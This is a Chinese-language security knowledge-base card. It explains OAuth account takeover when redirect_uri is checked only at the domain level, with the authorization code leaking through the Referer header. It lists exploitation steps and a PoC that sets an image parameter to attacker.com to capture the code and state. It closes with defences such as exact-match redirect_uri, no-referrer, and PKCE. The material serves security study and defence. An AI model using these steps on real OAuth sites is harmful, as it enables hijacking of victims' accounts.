---
id: web-generic-oauth-subdomain-redirect-uri-referer-code-leak
title: OAuth redirect_uri 只校验主域放行任意子域：在可控制内容的子域放图片，回调 URL 的 code/state 经 Referer 泄露给攻击者
type: scenario
domain: web
path: web/generic/oauth
technique: oauth-subdomain-redirect-uri-referer-code-leak
tags:
- web
- oauth
- redirect-uri
- referer-leak
- authorization-code
- account-takeover
- subdomain
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1206
  verified_at: '2026-12-14T02:37:16+08:00'
  notes: 已对照原文与11张截图核对：redirect_uri 子域级校验、Referer 泄露 code/state、weibopic 图片参数变体与图04/06-08一致；dedup 与 arbitrary-redirect-uri 卡的差异（存在域名白名单、Referer 侧漏而非直接回跳）理由成立。
url: /docs/web/generic/oauth/web-generic-oauth-subdomain-redirect-uri-referer-code-leak/
draft: false
kb_aliases:
- redirect_uri 子域名校验绕过
- Referer 泄露 OAuth code
- 图片 Referer 窃取授权码
- weibopic referer 泄露
- 第三方登录回调 referer
---

## 一句话结论

当 OAuth 应用把 `redirect_uri` 白名单配置成"只校验主域/域名后缀"而不是完整 URL 精确匹配时，攻击者可以把 `redirect_uri` 改到同一主域下任意一个自己能控制内容的子域（UGC 页面、可插入图片的地址）；用户完成授权后回调 URL（含 `code`、`state`）成为页面内图片请求的 `Referer` 发给攻击者服务器，攻击者用泄露的 code 重放登录即可接管账号。即使 redirect_uri 配置正确，绑定页上可控的昵称/头像图片参数（如 `weibopic=`）也能造成同样的 Referer 泄露。

## 原理

- **子域名级白名单**：第三方平台（如微博开放平台）不强制校验回调域，全看应用开发者配置。常见错误配置是只登记主域 `aaa.com` 或允许 `*.aaa.com`，而不是完整回调 URL（协议+主机+路径）精确匹配。于是 `redirect_uri=https://任意子域.aaa.com/...` 都能通过。
- **Referer 泄露**：回调页 URL 形如 `https://passport.aaa.com/auth?code=...&state=...`；只要该页面加载了任何指向攻击者服务器的资源（攻击者在可控子域插入的 `<img>`），浏览器会把完整回调 URL 作为 `Referer` 发送，code 与 state 随之泄露。攻击者无需控制回调页本身，只需在允许的子域上有一处可注入图片/链接的内容。
- **绑定页图片参数变体**：部分应用在"首次第三方登录需绑定"页把第三方昵称/头像作为 URL 参数（如 `weiboname=...&weibopic=https://img.weibo.com/xxx.jpg`）渲染；攻击者把头像换成自己服务器上的图片地址，受害者打开绑定页即把含 code 的回调 URL 作为 Referer 发到攻击者服务器——redirect_uri 配置再严格也无法阻止。
- **重放**：拿到 code 后在攻击者浏览器请求合法回调（或直接用 code 换 token），完成登录/绑定；若 code 与 state 均泄露，缺 state 校验的应用可直接重放。
- **平台差异**：QQ 互联已强制回调地址校验（修改 redirect_uri 返回 `redirect uri is illegal(100010)`），微博不强制，风险完全取决于应用配置。

## 触发条件

- OAuth 应用回调白名单只做域名/后缀匹配，允许同主域其它子域；
- 攻击者能在某个允许的子域上放置内容（图片、发帖、用户资料等）或能影响绑定页渲染的图片 URL；
- 用户完成第三方授权（或打开绑定页），页面加载攻击者控制的资源；
- 应用兑换 code 时不绑定发起会话（无 PKCE/state 校验），允许重放。

## 利用步骤

1. 抓取第三方登录授权链接，把 `redirect_uri` 改成同主域下另一个子域（如 `https://other.aaa.com/`）观察是否被放行。
2. 在该子域找一处可插入图片/UGC 的位置（发帖、头像、评论），把图片地址指向攻击者服务器。
3. 诱导受害者访问构造的授权链接并完成授权；回调页 URL 作为 Referer 随图片请求发到攻击者日志。
4. 从 Referer 提取 `code`/`state`，在攻击者浏览器访问合法回调 `https://passport.aaa.com/auth?code=...&state=...` 完成登录/绑定，接管账号。
5. 变体：不动 redirect_uri，直接把绑定页的 `weibopic` 参数改为攻击者图片地址，等待受害者打开绑定页泄露 Referer。

## PoC

```
原授权链接：
https://api.weibo.com/oauth2/authorize?client_id=...&response_type=code&redirect_uri=https%3A%2F%2Fpassport.aaa.com%2Fauth&state=...

改 redirect_uri 到可控子域：
...&redirect_uri=https%3A%2F%2Fother.aaa.com%2Fimg-page

攻击者日志收到的请求：
GET /x.jpg
Referer: https://www.aaa.com/auth?code=565B415BD1DE9&state=1583668657

绑定页图片参数泄露：
https://passport.aaa.com/account/sina?code=...&weiboname=testtest&weibopic=https://attacker.com/x.jpg
```

## 变体与关联

- 与 `web-generic-oauth-arbitrary-redirect-uri-code-theft`（redirect_uri 完全无白名单、code 直接 302 到攻击者）不同：本卡 redirect_uri 有域名级限制，code 靠 Referer 侧漏；与 `web-generic-oauth-referer-callback-host-token-leak-login-csrf-ato`（服务端用 Referer 决定回调主机）不同：本卡是浏览器端 Referer 泄露。
- 变体：同思路适用于 implicit 流程的 fragment（若页面资源请求带 fragment 则不会，但跳转后 URL 可能被记录）、以及任何把 code/token 放在 URL 上的回调页面。

## 检测与防御

- `redirect_uri` 按完整 URL（scheme+host+path）精确白名单，禁止通配子域；
- 回调页设置 `Referrer-Policy: no-referrer`，页面内不加载第三方资源；
- 授权码绑定 client 与 PKCE、一次性使用并与发起会话绑定；校验 state；
- 绑定页不要把第三方昵称/头像等可控值拼成可外链的图片 URL，或对图片域名做白名单。
